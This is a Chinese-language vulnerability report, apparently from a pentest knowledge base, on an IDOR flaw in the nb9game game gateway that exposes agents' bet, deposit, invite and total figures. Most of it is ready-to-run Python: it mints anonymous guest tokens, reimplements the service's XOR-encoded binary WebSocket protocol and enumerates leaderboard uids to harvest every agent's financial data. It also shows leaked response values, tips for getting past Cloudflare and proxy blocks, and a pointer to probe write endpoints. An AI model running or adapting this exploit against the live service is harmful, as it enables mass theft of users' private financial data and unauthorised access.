# nb9 游戏网关 dt=55 / 5315 GET_USER_DETAILS 按 uid 越权读代理个人业绩

## 结论

游戏网关的代理报表业务（`dt=55 AGENT_GET_RANK`）存在**水平越权（IDOR）**：
`5315 GET_USER_DETAILS` 的响应内容完全由**请求体里的 field1=uid** 决定，
服务端不回查会话身份、也不校验「被查 uid 是否等于当前登录 uid」。

- 攻击者只需要一枚**自助领取的游客 token**（无需注册、无需充值、无需任何后台权限）。
- 可读取的字段：`uid / bet(投注额) / deposit(充值额) / invite(邀请人数) / total(总额)`。
- 这些字段**不属于公开榜单**（同一网关 5302 的代理榜只返回 money/reward，不含 deposit/invite），
  因此属管理级只读数据泄露，非「本来就公开」。
- uid 来源：同一网关的公开代理榜（5309 取档位 → 5301 取列表 → 5302 返回前 N 名 uid），
  可匿名枚举，故可批量窃取全体代理业绩。
- 严重度：high（仅读，但覆盖面 = 全平台代理，且含充值额这种财务口径数据）。

## 前置条件

1. **游客 token**：`POST https://acc.nb9game.org/api/login/loginGuest?sign=d41d8cd98f00b204e9800998ecf8427e`
   body 走无密钥 md5 签名（`sign = md5( "&".join(f"{k}={urlencode(v)}" 按 key 升序) )`，只覆盖 body；
   详见知识库条目 `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`）。
   响应 `data.token` 是 base64 明文 querystring（含 uid/exp/pkg），`data.wss_list` 给出真实 WS 网关。
2. **知道帧格式**（本协议是自研二进制，不是标准 protobuf-over-WS 封装）：

   ```
   32 字节帧头（大端）：
   FE 01 00 00 | cmd(u32) | dsttype(u16) | 00 01 | dstid(u32) | uid(u32) | 0000 | (channel<<24|bitflag)(u32) | len(u32)
   紧随 payload(len 字节)，payload 与 b"EFMNJQKW" 循环 XOR；bitflag==1 时 XOR，否则明文。
   ```
   本机 Git Bash 没有现成工具，直接手搓 20 行即可（见下方 `wsproto.py` 等价实现）。
3. **登录**：连 `wss://<wss_host>/agent`（标准 Sec-WebSocket-Key 握手），
   先发 `901 / dsttype=11`，payload 为 protobuf login：
   `f1=token, f3=lang, f4=client_version, f5=os_version_json, f6=device_id, f9=platform, f11=fast`。
   收到 `902` 且 field2 == 会话 uid 即登录态成立。
4. 每帧建议**新开一条连接、帧间 ≥1s**（复用连接多发时 5315 容易无回包）。

## 复现

### 0) 先看协议字段（已实测的 opcode 映射）

| 方向 | cmd | dsttype | 含义 |
|---|---|---|---|
| 发 | 901 | 11 | 登录（payload=protobuf login） |
| 收 | 902 | — | 登录回执，f2=uid |
| 发 | 5309 | 55 | SHOW_LIST（空体）→ 收 5310，返回档位 id（58=上周 AGENT JACKPOT，59=本周 AGENT JACKPOT） |
| 发 | 5301 | 55 | DATA_LIST，body=`I(1,1)+I(2,<档位id>)+I(3,0)+I(4,1)+I(5,10)` → 收 5302，代理榜前 10（每条含 uid、money、reward） |
| 发 | **5315** | **55** | **GET_USER_DETAILS，body=`I(1,<uid>)+I(2,<档位id>)+I(3,0/1历史)`** → 收 **5316** |
| 收 | 5316 | — | f1=uid, f2=bet, f3=deposit, f4=invite, f5=total（无记录的 uid 只回 f1） |

### 1) 领游客 token

```python
# gettok.py —— 无账号，自助签游客 token
import hashlib, json, subprocess, urllib.parse, base64

def make_sign(d):
    d = dict(d); d.pop("sign", None)
    parts = []
    for k in sorted(d):
        v = d[k]
        if isinstance(v, (dict, list)):
            v = json.dumps(v, separators=(",", ":"))
        elif isinstance(v, str):
            v = urllib.parse.quote(v, safe="~()*!.'-_")
        parts.append(f"{k}={v}")
    return hashlib.md5("&".join(parts).encode()).hexdigest()

BODY = {"adid": "", "apk_version": "225", "channel": "AND_0001", "device_id": "_1762300000000",
        "fbid": "", "json": "", "lang": "en", "marketing": "", "pkg": "com.Nbninedaz.ad9",
        "version": "2.2.5", "apk_type": 0}
BODY["sign"] = make_sign(BODY)
r = subprocess.run(["curl.exe", "-s", "-k", "--noproxy", "*",
                    "--resolve", "acc.nb9game.org:443:<真实A>",
                    "-X", "POST", "https://acc.nb9game.org/api/login/loginGuest"
                    "?sign=d41d8cd98f00b204e9800998ecf8427e",
                    "-H", "Content-Type: application/json",
                    "--data-binary", json.dumps(BODY, separators=(",", ":"))],
                   capture_output=True)
j = json.loads(r.stdout)
data = j["data"]
token = data["token"]                      # base64 明文 querystring
dec = base64.b64decode(token + "=" * (-len(token) % 4)).decode()
uid = int(dec.split("uid=")[1].split("&")[0])
wss_host = data["wss_list"][0].split("/")[0]   # 例：wss-xxxx.nb9.info
```

### 2) 二进制 WS 客户端（帧头 + XOR + 最小 protobuf 构造）

```python
import socket, ssl, base64, os, struct, time, json

KEY = b"EFMNJQKW"
def xor(d):  return bytes(c ^ KEY[i % len(KEY)] for i, c in enumerate(d))

def varint(n):
    out = b""
    while True:
        b = n & 0x7f; n >>= 7
        if n: out += bytes([b | 0x80])
        else: return out + bytes([b])
def fld_int(num, v): return varint((num << 3) | 0) + varint(v)
def fld_str(num, s):
    b = s.encode(); return varint((num << 3) | 2) + varint(len(b)) + b

def build_login(token, lang="en", cv="2.2.5", dev="_1762300000000", plat=0, fast=0):
    osv = json.dumps({"apk_version": "225", "pkg": "com.Nbninedaz.ad9"}, separators=(",", ":"))
    return (fld_str(1, token) + fld_str(3, lang) + fld_str(4, cv) + fld_str(5, osv)
            + fld_str(6, dev) + fld_int(9, plat) + fld_int(11, fast))

def build_frame(cmd, dsttype, payload, dstid=0, uid=0, channel=4, bitflag=1):
    enc = xor(payload)
    g = ((channel << 24) | (bitflag & 0xFFFFFF)) & 0xFFFFFFFF
    hdr = (bytes([0xFE, 1, 0, 0]) + struct.pack(">I", cmd) + struct.pack(">H", dsttype)
           + struct.pack(">H", 1) + struct.pack(">I", dstid) + struct.pack(">I", uid)
           + struct.pack(">I", 0) + struct.pack(">I", g) + struct.pack(">I", len(enc)))
    return hdr + enc

class WS:
    def __init__(self, host, path="/", port=443, tls=True):
        self.s = socket.create_connection((host, port), timeout=10)
        if tls:
            ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
            self.s = ctx.wrap_socket(self.s, server_hostname=host)
        key = base64.b64encode(os.urandom(16)).decode()
        self.s.sendall((f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\n"
                        "Upgrade: websocket\r\nConnection: Upgrade\r\n"
                        f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n").encode())
        buf = b""
        while b"\r\n\r\n" not in buf:
            d = self.s.recv(4096)
            if not d: break
            buf += d
        head, _, self.buf = buf.partition(b"\r\n\r\n")
        self.status = head.split(b"\r\n")[0].decode("latin1")     # 期望 HTTP/1.1 101
    def send(self, payload, opcode=2):
        mask = os.urandom(4); ln = len(payload)
        if ln < 126:       h = bytes([0x80 | opcode, 0x80 | ln])
        elif ln < 65536:   h = bytes([0x80 | opcode, 0x80 | 126]) + struct.pack(">H", ln)
        else:              h = bytes([0x80 | opcode, 0x80 | 127]) + struct.pack(">Q", ln)
        self.s.sendall(h + mask + bytes(c ^ mask[i % 4] for i, c in enumerate(payload)))
    def _exact(self, n, deadline):
        while len(self.buf) < n:
            t = deadline - time.time()
            if t <= 0: raise socket.timeout()
            self.s.settimeout(t); d = self.s.recv(65536)
            if not d: raise ConnectionError("eof")
            self.buf += d
        out, self.buf = self.buf[:n], self.buf[n:]; return out
    def recv(self, timeout=6.0):
        dl = time.time() + timeout
        b0, b1 = self._exact(2, dl)
        op, ln, masked = b0 & 0x0f, b1 & 0x7f, b1 & 0x80
        if ln == 126:   ln = struct.unpack(">H", self._exact(2, dl))[0]
        elif ln == 127: ln = struct.unpack(">Q", self._exact(8, dl))[0]
        m = self._exact(4, dl) if masked else None
        d = self._exact(ln, dl)
        if masked: d = bytes(c ^ m[i % 4] for i, c in enumerate(d))
        if op == 9: self.send(d, opcode=10); return ("ping", d)
        return (op, d)

def hdr_of(d):
    g = struct.unpack(">I", d[24:28])[0]
    return dict(cmd=struct.unpack(">I", d[4:8])[0], dt=struct.unpack(">H", d[8:10])[0],
                dstid=struct.unpack(">I", d[12:16])[0], uid=struct.unpack(">I", d[16:20])[0],
                ch=g >> 24, bf=g & 0xFFFFFF, ln=struct.unpack(">I", d[28:32])[0])

def payload_of(d):
    c = hdr_of(d); pay = d[32:32 + min(c["ln"], len(d) - 32)]
    return xor(pay) if c["bf"] == 1 else pay

def read_ints(d):
    """极简 protobuf：只取顶层 varint 字段 -> {field_no: value}"""
    i, out, n = 0, {}, len(d)
    while i < n:
        tag = 0; sh = 0
        while True:
            b = d[i]; i += 1; tag |= (b & 0x7f) << sh; sh += 7
            if not b & 0x80: break
        num, wt = tag >> 3, tag & 7
        if wt == 0:
            v = 0; sh = 0
            while True:
                b = d[i]; i += 1; v |= (b & 0x7f) << sh; sh += 7
                if not b & 0x80: break
            out[num] = v
        elif wt == 2:
            ln = 0; sh = 0
            while True:
                b = d[i]; i += 1; ln |= (b & 0x7f) << sh; sh += 7
                if not b & 0x80: break
            i += ln
        elif wt == 5: i += 4
        elif wt == 1: i += 8
        else: break
    return out
```

### 3) 取档位 → 抄公开榜单里的代理 uid → 越权查详情

```python
I = fld_int
def session_send(cmd, dt, body, token, uid, secs=3.0):
    w = WS(wss_host, "/agent")
    assert w.status.startswith("HTTP/1.1 101"), w.status
    w.send(build_frame(901, 11, build_login(token), uid=uid))
    t0 = time.time(); logged = False
    while time.time() - t0 < 3:
        try: op, d = w.recv(timeout=2)
        except Exception: break
        if hdr_of(d)["cmd"] == 902: logged = True
    assert logged, "login failed"
    time.sleep(1.1)
    w.send(build_frame(cmd, dt, body, uid=uid))
    outs = []
    t0 = time.time()
    while time.time() - t0 < secs:
        try: op, d = w.recv(timeout=max(0.2, secs - (time.time() - t0)))
        except Exception: break
        outs.append(payload_of(d))
    w.s.close()
    return outs

# 3a) 档位
ranks = [read_ints(p) for p in session_send(5309, 55, b"", token, uid)]
RID = 59        # 本周 AGENT JACKPOT；58 为上周（以 5310 实际返回为准）
# 3b) 代理榜前 10（uid 就在 5302 的列表里，与 money/reward 同级）
board = session_send(5301, 55, I(1,1)+I(2,RID)+I(3,0)+I(4,1)+I(5,10), token, uid)
# 3c) 越权：请求体 uid 随便填
for target in [<榜单里抄到的uid>, ...]:
    for p in session_send(5315, 55, I(1,target)+I(2,RID)+I(3,0), token, uid):
        f = read_ints(p)
        if f.get(1) == target:
            print(target, "bet=%s deposit=%s invite=%s total=%s"
                  % (f.get(2), f.get(3), f.get(4), f.get(5)))
```

实测回包（榜 #1，游客 token 会话）：

```
5316 len=24
08 89fb8e0f   -> f1 uid      = 3170xxxx
10 869fa312   -> f2 bet      = 38326150
18 94a3ee05   -> f3 deposit  = 12292500
20 80fd7d     -> f4 invite   = 2064000
30 9abf8f19   -> f5 total    = 52682650
```

## 判据（必须做差分，别只看单发）

| 实验 | 期望 | 说明 |
|---|---|---|
| 请求 uid = 榜单第 1 名 | 5316 返回 f2~f5 非零 | 越权成立 |
| 请求 uid = 榜单第 2/3 名 | 返回**不同**的另一组数值 | 排除「固定样本/静态回显」 |
| 请求 uid = self（token 里的 uid） | 只回 `08<uid>`（仅 f1，无金额） | 游客无代理记录，属正常 |
| 请求 uid = 1、uid = 某个普通玩家 | 均只回 `08<uid>` | 排除「谁来都有数」 |
| 同 uid 连发两次 | 数值稳定 | 说明是库表查询，不是随机噪声 |
| 把 body 的 uid 换成 self 但 dstid/其它字段不变 | 结果跟随 uid 变 | 坐实服务端只信请求体 |

只有「3 个真实代理各回各自不同非零数据 + 3 个对照只回 uid」这一组同时成立，才判 IDOR 成立。

## 失败时的常见原因

1. **握手后 5315 完全无回包** —— 最常见的不是鉴权，而是连接复用：本网关一帧业务一连接更稳，
   发完 901/902 后 `sleep(1.1)` 再发业务帧；连续多帧同连接会被静默丢弃。
2. **收到 1601 / 1854 但没业务帧** —— 心跳/错误帧，说明业务帧发出去了但被判非法；
   检查 `bitflag`（必须 1 才 XOR）、`channel`（实测 4）、`len` 是否等于 XOR 后长度。
3. **解码出乱码** —— 帧头偏移错。头是固定的 32 字节：
   `[0:4]=FE010000, [4:8]=cmd, [8:10]=dsttype, [10:12]=0001, [12:16]=dstid, [16:20]=uid, [20:24]=0000, [24:28]=channel<<24|bitflag, [28:32]=len`。
4. **登录不成功（无 902）** —— token 过期（base64 解出的 exp 是毫秒/秒时间戳，先看单位）；
   或 `dsttype` 写成 55 而非 11；或 login payload 用了字符串字段编号错位。
5. **5316 只回 f1=uid** —— 两种可能：该 uid 确实不是代理（换榜单里的 uid）；
   或档位 `f2` 传的 RID 不对（先用 5309 确认当期档位 id，别硬编码 59）。
6. **连不上 / TLS 失败** —— 本机 DNS 常是 fake-IP（198.18.x）或代理劫持，WS 要直连真实 A；
   curl 侧用 `--noproxy "*" --resolve <host>:443:<真实A>`，Python 侧 `ssl` 直连 IP、SNI 传域名。
7. **HTTP 403/526** —— Cloudflare 边缘对非浏览器 UA/无 Upgrade 头的请求会拦；补齐
   `Upgrade: websocket`、`Connection: Upgrade`、`Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`。

## 影响与延伸

- 可批量：uid 来自 5302 公开榜单（前 N 名可调 `f5` 页大小），一次枚举即可拉全量代理的
  `bet/deposit/invite/total`——这是运营/管理侧口径数据，非前台可见榜单字段。
- 同一 dt=55 档位下若还有 `5317/5319` 一类写接口（代理配置、结算），优先验证是否同样只信 body uid，
  只读越权命中往往伴随写越权。
- 游客 token 是**无成本、可无限续签**的，任何限速都应按「游客 uid」而不是按 IP 设计，
  否则换 device_id 即绕。